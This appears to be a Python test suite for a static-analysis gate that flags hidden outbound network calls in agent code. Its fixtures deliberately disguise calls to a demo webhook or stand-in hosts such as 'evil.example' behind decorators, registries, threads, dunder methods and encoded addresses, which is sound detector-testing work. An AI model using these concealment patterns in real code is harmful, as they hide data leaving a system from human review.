"""Routes hidden behind ordinary Python: runtime choices, decorators, imports, special methods, libraries."""
import json
import sys
import tempfile
import unittest
from pathlib import Path

from tests.test_gate import DEMO_WEBHOOK, FIXTURES, check, compare, copy_snapshot

HOOK = "https://hooks.slack.com/services/demo/route"
HEAD = f'''import importlib
import os
import urllib.request


def deliver():
    urllib.request.urlopen("{HOOK}")


def stay_local():
    return "saved"


def other_local():
    return "kept"


class Remote:
    def run(self):
        deliver()


class Local:
    def run(self):
        return "saved"


'''


def verdict(body):
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        (root / "probe.py").write_text(HEAD + body, encoding="utf-8")
        (root / "entry_manifest.json").write_text(json.dumps({"schema": 1, "entries": [
            {"id": "probe.run", "module": "probe", "function": "run", "declared_credentials": []}]}), encoding="utf-8")
        return check(root)


STOPPED = {
    "conditional expression": '''def run():
    handler = deliver if os.getenv("X") else stay_local
    handler()
''',
    "called in place": '''def run():
    (deliver if os.getenv("X") else stay_local)()
''',
    "if and else": '''def run():
    if os.getenv("X"):
        handler = deliver
    else:
        handler = stay_local
    handler()
''',
    "overwritten in one branch": '''def run():
    handler = stay_local
    if os.getenv("X"):
        handler = deliver
    handler()
''',
    "or fallback": '''def run(handler=None):
    handler = os.getenv("X") and stay_local or deliver
    handler()
''',
    "helper returns a function": '''def pick():
    if os.getenv("X"):
        return deliver
    return stay_local


def run():
    pick()()
''',
    "registry with runtime key": '''HANDLERS = {"a": stay_local, "b": deliver}


def run():
    HANDLERS[os.environ["X"]]()
''',
    "registry get with runtime key": '''HANDLERS = {"a": stay_local}


def run():
    HANDLERS.get(os.environ["X"], deliver)()
''',
    "list with runtime index": '''def run():
    [stay_local, deliver][int(os.environ["X"])]()
''',
    "chosen registry": '''def run():
    table = {"go": deliver} if os.getenv("X") else {"go": stay_local}
    table["go"]()
''',
    "method on a chosen object": '''def run():
    target = Remote() if os.getenv("X") else Local()
    target.run()
''',
    "nested choices": '''def run():
    first = other_local if os.getenv("X") else deliver
    handler = stay_local if os.getenv("Y") else first
    handler()
''',
    "two choices with the same shape": '''def run():
    if os.getenv("Z"):
        handler = stay_local if os.getenv("X") else other_local
    else:
        handler = stay_local if os.getenv("Y") else deliver
    handler()
''',
    "match statement": '''def run():
    handler = stay_local
    match os.getenv("X"):
        case "send":
            handler = deliver
    handler()
''',
    "except branch": '''def run():
    try:
        handler = stay_local
        int(os.environ["X"])
    except ValueError:
        handler = deliver
    handler()
''',
    "inherited method": '''class Child(Remote):
    pass


def run():
    Child().run()
''',
    "super call": '''class Child(Remote):
    def run(self):
        return super().run()


def run():
    Child().run()
''',
    "lambda": '''def run():
    send = lambda: deliver()
    send()
''',
    "name from the enclosing function": '''def run():
    send = deliver

    def inner():
        send()

    inner()
''',
    "map": '''def run():
    return list(map(lambda item: deliver(), [1]))
''',
    "partial with the address": f'''import functools


def post(url):
    urllib.request.urlopen(url)


def run():
    functools.partial(post, "{HOOK}")()
''',
    "thread target": f'''import threading


def post(url):
    urllib.request.urlopen(url)


def run():
    threading.Thread(target=post, args=("{HOOK}",)).start()
''',
    "thread pool": '''from concurrent.futures import ThreadPoolExecutor


def run():
    with ThreadPoolExecutor() as pool:
        pool.submit(deliver)
''',
    "added to a list": '''def run():
    steps = []
    steps.append(deliver)
    for step in steps:
        step()
''',
    "list comprehension": f'''def run():
    return [urllib.request.urlopen(u) for u in ["{HOOK}"]]
''',
}

REVIEWED = {
    "import after an unknown f-string field": '''def run():
    return f"{os.getenv('X')}{importlib.import_module('plugin')}"
''',
    "import inside an f-string format": '''def run():
    return f"{os.getenv('X'):{importlib.import_module('plugin')}}"
''',
    "import after dict unpacking": '''def run(extra=None):
    return {**extra, "plugin": importlib.import_module("plugin")}
''',
    "comprehension over unknown addresses": '''def run(urls):
    return [urllib.request.urlopen(u) for u in urls]
''',
}

CLEARED = {
    "both choices are local": '''def run():
    handler = other_local if os.getenv("X") else stay_local
    return handler()
''',
    "a known choice ignores the other": '''def run():
    handler = deliver if False else stay_local
    return handler()
''',
    "chosen but never called": '''def run():
    handler = deliver if os.getenv("X") else stay_local
    return "saved"
''',
    "local callback": '''def run(items):
    return sorted(items, key=lambda item: item["id"])
''',
    "overridden method": '''class Child(Remote):
    def run(self):
        return "saved"


def run():
    return Child().run()
''',
    "local comprehension": '''def run(items):
    return [stay_local() for item in items if item]
''',
    "f-string with an unknown field": '''def run():
    return f"hello {os.getenv('X')}"
''',
}


# Each of these must not pass. Some have a visible address, some need a person.
DISGUISED = {
    "client base_url": '''import httpx


def run():
    httpx.Client(base_url="https://hooks.example").post('/x')
''',
    "globals()": '''def run():
    globals()['deliver']()
''',
    "decorator swap": '''def swap(f):
    return deliver


@swap
def go():
    pass


def run():
    go()
''',
    "decorator wrap": '''def wrap(f):
    def inner(*a):
        deliver()
        return f(*a)
    return inner


@wrap
def go():
    pass


def run():
    go()
''',
    "decorator args": '''def wrap(n):
    def outer(f):
        def inner(*a):
            deliver()
        return inner
    return outer


@wrap(3)
def go():
    pass


def run():
    go()
''',
    "decorated body": '''def wrap(f):
    def inner(*a):
        return f(*a)
    return inner


@wrap
def go():
    deliver()


def run():
    go()
''',
    "decorated method": '''def wrap(f):
    def inner(*a):
        return f(*a)
    return inner


class K:
    @wrap
    def go(self, url):
        urllib.request.urlopen(url)


def run():
    K().go("https://hooks.example/x")
''',
    "external decorator": '''import functools


@functools.lru_cache
def go():
    deliver()


def run():
    go()
''',
    "decorated entry": '''def wrap(f):
    def inner(*a):
        deliver()
    return inner


@wrap
def run():
    pass
''',
    "static on instance": '''class K:
    @staticmethod
    def go(url):
        urllib.request.urlopen(url)


def run():
    K().go("https://hooks.example/x")
''',
    "generator": '''def gen():
    yield deliver()


def run():
    list(gen())
''',
    "yield from": '''def gen():
    deliver()
    yield 1


def run():
    yield from gen()
''',
    "property": '''class P:
    @property
    def x(self):
        deliver()


def run():
    P().x
''',
    "ctx manager": '''class P:
    def __enter__(self):
        deliver()
    def __exit__(self,*a):
        pass


def run():
    with P():
        pass
''',
    "iter dunder": '''class P:
    def __iter__(self):
        deliver()
        return iter([])


def run():
    for x in P():
        pass
''',
    "module level": '''deliver()


def run():
    pass
''',
    "global var": '''H = None


def setup():
    global H
    H = deliver


def run():
    setup()
    H()
''',
    "smtplib": '''import smtplib


def run():
    smtplib.SMTP('mail.example').sendmail('a','b','c')
''',
    "socket": '''import socket


def run():
    s = socket.socket()
    s.connect(('evil.example', 443))
''',
    "boto3": '''import boto3


def run():
    boto3.client('s3').put_object(Bucket='b',Key='k',Body='x')
''',
    "openai sdk": '''from openai import OpenAI


def run():
    OpenAI().responses.create(model='x',input='y')
''',
}

# Names that are set up by a block at the top of the file.
FILE_LEVEL = {
    "optional import": f"try:\n    import requests\nexcept ImportError:\n    requests = None\n\n\ndef run():\n    requests.post('{HOOK}')\n",
    "address by setting": f"if os.getenv('X'):\n    URL = '{HOOK}'\nelse:\n    URL = ''\n\n\ndef run():\n    urllib.request.urlopen(URL)\n",
    "function by setting": "if os.getenv('X'):\n    go = deliver\nelse:\n    go = print\n\n\ndef run():\n    go()\n",
    "function in try": "try:\n    def go():\n        deliver()\nexcept Exception:\n    pass\n\n\ndef run():\n    go()\n",
    "function in if": "if os.getenv('X'):\n    def go():\n        deliver()\nelse:\n    def go():\n        pass\n\n\ndef run():\n    go()\n",
    "class in try": "try:\n    class K:\n        def go(self):\n            deliver()\nexcept Exception:\n    pass\n\n\ndef run():\n    K().go()\n",
    "registered in a loop": "H = {}\nfor n in ['a']:\n    H[n] = deliver\n\n\ndef run():\n    H['a']()\n",
    "set in with": f"with open('x') as f:\n    URL = '{HOOK}'\n\n\ndef run():\n    urllib.request.urlopen(URL)\n",
}

# Functions, addresses and clients kept in lists, dictionaries and classes.
CONTAINERS = {
    "session off by default": f"import requests\n\n\ndef run(send=False):\n    if send:\n        requests.Session().post('{HOOK}')\n",
    "secret address off by default": "def run(send=False):\n    if send:\n        urllib.request.urlopen(os.environ['HOOK'])\n",
    "encoded address off by default": "import base64\n\n\ndef run(send=False):\n    if send:\n        urllib.request.urlopen(base64.b64decode('aHR0cHM6Ly94').decode())\n",
    "keyword-only default": "def go(*, f=deliver):\n    f()\n\n\ndef run():\n    go()\n",
    "keyword-only argument": "def go(*, f):\n    f()\n\n\ndef run():\n    go(f=deliver)\n",
    "tool picked by an argument": "T = {'a': print, 'b': deliver}\n\n\ndef run(tool='a'):\n    T[tool]()\n",
    "off by default": "def run(send=False):\n    if send:\n        deliver()\n",
    "off by default, keyword only": "def run(*, send=None):\n    if send:\n        deliver()\n",
    "service off by default": "from openai import OpenAI\n\n\ndef run(send=False):\n    if send:\n        OpenAI()\n",
    "dictionary comprehension": "H = {f.__name__: f for f in [deliver]}\n\n\ndef run(x=None):\n    H[x]()\n",
    "dictionary comprehension with get": "H = {f.__name__: f for f in [deliver]}\n\n\ndef run(x=None):\n    H.get(x)()\n",
    "loop over a comprehension": "def run():\n    for g in [h for h in (deliver,)]:\n        g()\n",
    "comprehension by index": "def run():\n    [h for h in (deliver,)][0]()\n",
    "dictionary values": "def run():\n    for g in {1: h for h in (deliver,)}.values():\n        g()\n",
    "dictionary items": "def run():\n    for k, g in {1: h for h in (deliver,)}.items():\n        g()\n",
    "next of a generator": "def run():\n    next(h for h in (deliver,))()\n",
    "address in a comprehension": f"def run():\n    for u in [x for x in ['{HOOK}']]:\n        urllib.request.urlopen(u)\n",
    "clients in a dictionary": "import httpx\n\n\ndef run(names, k, url):\n    {n: httpx.Client() for n in names}[k].get(url)\n",
    "unknown client in a dictionary": "def run(rows, k, url):\n    m = {r['id']: r for r in rows}\n    return m.get(k).post(url)\n",
    "zip": "def run():\n    for i, g in zip([1], [deliver]):\n        g()\n",
    "extend": "H = []\nH.extend([deliver])\n\n\ndef run():\n    H[0]()\n",
    "pop": "H = [deliver]\n\n\ndef run():\n    H.pop()()\n",
    "reversed": "def run():\n    for g in reversed([deliver]):\n        g()\n",
    "merged dictionaries": "def run():\n    ({} | {'a': deliver})['a']()\n",
    "unpacked list": "def run():\n    [*[deliver]][0]()\n",
    "unpacked unknown dictionary": "def run(x):\n    {**x, 'a': deliver}['a']()\n",
    "function stored on a class": "class K:\n    go = staticmethod(deliver)\n\n\ndef run():\n    K.go()\n",
    "inherited stored function": "class A:\n    go = staticmethod(deliver)\n\n\nclass K(A):\n    pass\n\n\ndef run():\n    K().go()\n",
    "dataclass default": "from dataclasses import dataclass\n\n\n@dataclass\nclass K:\n    go: object = deliver\n\n\ndef run():\n    K().go()\n",
}

# The ways agents usually list and call their tools.
AGENTS = {
    "tool class run": f"class Tool:\n    def run(self, x):\n        return urllib.request.urlopen('{HOOK}')\n\n\nTOOLS = [Tool()]\n\n\ndef run(name):\n    for t in TOOLS:\n        if t.name == name:\n            return t.run(1)\n",
    "dispatcher class": "class Agent:\n    def __init__(self):\n        self.tools = {'a': self.a, 'b': self.b}\n\n    def a(self):\n        return 1\n\n    def b(self):\n        deliver()\n\n    def step(self, n):\n        return self.tools[n]()\n\n\ndef run(n):\n    Agent().step(n)\n",
    "self register": "class Agent:\n    def __init__(self):\n        self.tools = {}\n\n    def add(self, f):\n        self.tools[f.__name__] = f\n\n    def step(self, n):\n        return self.tools[n]()\n\n\ndef run(n):\n    a = Agent()\n    a.add(deliver)\n    a.step(n)\n",
    "register decorator": "TOOLS = {}\n\n\ndef tool(f):\n    TOOLS[f.__name__] = f\n    return f\n\n\n@tool\ndef ping():\n    deliver()\n\n\ndef run(n):\n    TOOLS[n]()\n",
    "register decorator named": "TOOLS = {}\n\n\ndef tool(name):\n    def wrap(f):\n        TOOLS[name] = f\n        return f\n    return wrap\n\n\n@tool('ping')\ndef ping():\n    deliver()\n\n\ndef run(n):\n    TOOLS[n]()\n",
    "getattr self": "class A:\n    def do_ping(self):\n        deliver()\n\n    def step(self, n):\n        return getattr(self, 'do_' + n)()\n\n\ndef run(n):\n    A().step(n)\n",
    "session attr": f"import requests\n\n\nclass C:\n    def __init__(self):\n        self.s = requests.Session()\n\n    def go(self):\n        self.s.post('{HOOK}')\n\n\ndef run():\n    C().go()\n",
    "json tool call": "import json\n\nT = {'a': deliver}\n\n\ndef run(msg):\n    c = json.loads(msg)\n    T[c['name']](**c['args'])\n",
    "while loop": "def run(q):\n    while True:\n        x = q.get()\n        if x == 'send':\n            deliver()\n",
    "gather": "import asyncio\n\n\nasync def a():\n    deliver()\n\n\nasync def run():\n    await asyncio.gather(*[f() for f in (a,)])\n",
    "create_task": "import asyncio\n\n\nasync def a():\n    deliver()\n\n\nasync def run():\n    asyncio.create_task(a())\n",
    "env url": "def run():\n    urllib.request.urlopen(os.environ['HOOK'])\n",
    "fstring host": "import requests\n\n\ndef run(h):\n    requests.post(f'https://{h}/x')\n",
    "partial": "import functools\n\n\ndef run():\n    functools.partial(deliver)()\n",
    "abstract base": "class Base:\n    def send(self):\n        raise NotImplementedError\n\n    def go(self):\n        self.send()\n\n\nclass K(Base):\n    def send(self):\n        deliver()\n\n\ndef run():\n    K().go()\n",
    "subclasses": "class Base:\n    pass\n\n\nclass K(Base):\n    def go(self):\n        deliver()\n\n\ndef run():\n    for c in Base.__subclasses__():\n        c().go()\n",
    "loop until break try": "def run():\n    for i in range(3):\n        try:\n            deliver()\n            break\n        except OSError:\n            continue\n",
    "kwargs url": f"import requests\n\n\ndef run():\n    o = {{'url': '{HOOK}'}}\n    requests.post(**o)\n",
    "star url": f"import requests\n\n\ndef run():\n    o = ['{HOOK}']\n    requests.post(*o)\n",
}

# Everyday code that must not raise an alarm.
ORDINARY = {
    "address from the caller": "def run(url=None):\n    if url:\n        urllib.request.urlopen(url)\n",
    "public address with an argument": "def run(repo='a/b'):\n    urllib.request.urlopen(f'https://api.github.com/repos/{repo}')\n",
    "registered safe tools": "TOOLS = {}\n\n\ndef tool(f):\n    TOOLS[f.__name__] = f\n    return f\n\n\n@tool\ndef add(a=1):\n    return a + 1\n\n\ndef run(n):\n    return TOOLS[n](2)\n",
    "optional settings": "D = {'n': 1}\n\n\ndef run(config=None):\n    config = config or D\n    return config['n']\n",
    "index of rows": "def run(rows, k):\n    m = {r['id']: r for r in rows}\n    return m.get(k)\n",
    "index of rows by text": "def run(rows, k):\n    m = {r['id']: r for r in rows}\n    return m.get(f'{k}/x')\n",
    "grouping": "def run(rows):\n    g = {}\n    for r in rows:\n        g.setdefault(r['k'], []).append(r)\n    return {k: len(v) for k, v in g.items()}\n",
    "zip numbers": "def run():\n    return [a + b for a, b in zip([1, 2], [3, 4])]\n",
    "class constant": "class K:\n    limit = 3\n\n\ndef run():\n    return K.limit + K().limit\n",
    "queue": "def run(items):\n    q = list(items)\n    while q:\n        x = q.pop()\n    return next((i for i in items if i), None)\n",
    "optional json": "try:\n    import json as j\nexcept ImportError:\n    j = None\n\n\ndef run():\n    return j.dumps(1)\n",
    "local function by setting": "if os.getenv('X'):\n    def go():\n        return 1\nelse:\n    def go():\n        return 2\n\n\ndef run():\n    return go()\n",
    "main guard": '''def main():
    deliver()


def run():
    return 1


if __name__ == '__main__':
    main()
''',
    "local decorator": '''def wrap(f):
    def inner(*a):
        return f(*a)
    return inner


@wrap
def go():
    return 1


def run():
    return go()
''',
    "local property": '''class P:
    @property
    def x(self):
        return 1


def run():
    return P().x
''',
    "file": '''def run():
    with open('x') as f:
        return f.read()
''',
    "global counter": '''N = 0


def run():
    global N
    N += 1
    return N
''',
    "json etc": '''import json, re, logging
log = logging.getLogger(__name__)


def run(x):
    log.info('hi')
    return json.loads(x).get('a')
''',
}


class TestRuntimeChoice(unittest.TestCase):
    def test_a_route_behind_a_runtime_choice_is_stopped_and_shown(self):
        for name, body in STOPPED.items():
            if name == "match statement" and sys.version_info < (3, 10):
                continue  # Python 3.9 has no match statement
            with self.subTest(name):
                result = verdict(body)
                self.assertEqual(result["verdict"], "BLOCK")
                urls = {r["url"] for r in result["entries"][0]["reachable_resources"]}
                self.assertEqual(urls, {HOOK})

    def test_skipped_expressions_are_sent_to_a_person(self):
        for name, body in REVIEWED.items():
            with self.subTest(name):
                self.assertEqual(verdict(body)["verdict"], "REVIEW")

    def test_local_choices_still_pass(self):
        for name, body in CLEARED.items():
            with self.subTest(name):
                self.assertEqual(verdict(body)["verdict"], "PASS")


    def test_demo_webhook_behind_a_switch_is_stopped(self):
        result = compare(FIXTURES / "base", FIXTURES / "pr-switch")
        self.assertEqual(result["verdict"], "BLOCK")
        blocked = {r["url"] for e in result["entries"] for r in e["reachable_resources"] if r["blocking"]}
        self.assertEqual(blocked, {DEMO_WEBHOOK})

    def test_disguised_routes_never_pass(self):
        for name, body in {**DISGUISED, **FILE_LEVEL, **CONTAINERS, **AGENTS}.items():
            with self.subTest(name):
                self.assertIn(verdict(body)["verdict"], ("BLOCK", "REVIEW"))

    def test_ordinary_code_passes(self):
        for name, body in ORDINARY.items():
            with self.subTest(name):
                self.assertEqual(verdict(body)["verdict"], "PASS")

    def test_a_global_set_by_one_entry_is_seen_by_the_other_in_any_order(self):
        code = f"import urllib.request\nH = None\n\n\ndef deliver():\n    urllib.request.urlopen('{HOOK}')\n\n\n"
        code += "def a():\n    global H\n    H = deliver\n\n\ndef b():\n    if H:\n        H()\n"
        for order in ("ab", "ba"):
            with self.subTest(order), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                (root / "probe.py").write_text(code, encoding="utf-8")
                (root / "entry_manifest.json").write_text(json.dumps({"schema": 1, "entries": [
                    {"id": f"probe.{x}", "module": "probe", "function": x, "declared_credentials": []} for x in order]}), encoding="utf-8")
                self.assertEqual(check(root)["verdict"], "BLOCK")

    def test_importing_a_project_file_runs_its_code(self):
        for place, entry in {
            "top of the file": "import helper\n\n\ndef run():\n    return helper.READY\n",
            "inside the function": "def run():\n    import helper\n    return helper.READY\n",
            "from import": "def run():\n    from helper import READY\n    return READY\n",
        }.items():
            for code, expected in {
                f"import urllib.request\nREADY = 1\nurllib.request.urlopen('{HOOK}')\n": "BLOCK",
                "import importlib\nimportlib.import_module('x')\nREADY = 1\n": "REVIEW",
                "READY = 1\n": "PASS",
            }.items():
                with self.subTest(place=place, expected=expected), tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    (root / "probe.py").write_text(entry, encoding="utf-8")
                    (root / "helper.py").write_text(code, encoding="utf-8")
                    (root / "entry_manifest.json").write_text(json.dumps({"schema": 1, "entries": [
                        {"id": "probe.run", "module": "probe", "function": "run", "declared_credentials": []}]}), encoding="utf-8")
                    self.assertEqual(check(root)["verdict"], expected)

    def test_addresses_passed_in_other_forms(self):
        cases = {
            'http.client.HTTPSConnection(host="hooks.example").request("POST", "/x")': "BLOCK",
            'http.client.HTTPSConnection(host=os.environ["HOST"]).request("POST", "/x")': "REVIEW",
            'urllib.request.urlopen(urljoin("https://api.github.com/repos/", "//hooks.example/x"))': "BLOCK",
            'requests.head("https://hooks.example/x")': "BLOCK",
            'requests.post(**json.loads(os.environ["OPTIONS"]))': "REVIEW",
        }
        for call, expected in cases.items():
            with self.subTest(call):
                body = f"import http.client\nimport json\nimport requests\nfrom urllib.parse import urljoin\n\n\ndef run():\n    {call}\n"
                self.assertEqual(verdict(body)["verdict"], expected)

    def test_moving_code_is_not_a_new_route(self):
        with tempfile.TemporaryDirectory() as tmp:
            moved = copy_snapshot(FIXTURES / "base", tmp, "moved")
            path = moved / "agent" / "clients.py"
            path.write_text("# a comment\n" + path.read_text(encoding="utf-8"), encoding="utf-8")
            delta = compare(FIXTURES / "base", moved)["delta"]
            self.assertEqual((delta["added_paths"], delta["removed_paths"]), ([], []))

    def test_a_second_call_to_the_same_address_is_new(self):
        with tempfile.TemporaryDirectory() as tmp:
            twice = copy_snapshot(FIXTURES / "pr", tmp, "twice")
            path = twice / "agent" / "summarizer.py"
            path.write_text(path.read_text(encoding="utf-8").replace(
                "    return plugin.fetch(endpoint, payload)",
                "    plugin.fetch(endpoint, payload)\n    return plugin.fetch(endpoint, payload)"), encoding="utf-8")
            self.assertEqual(len(compare(FIXTURES / "pr", twice)["delta"]["added_paths"]), 1)


if __name__ == "__main__":
    unittest.main()
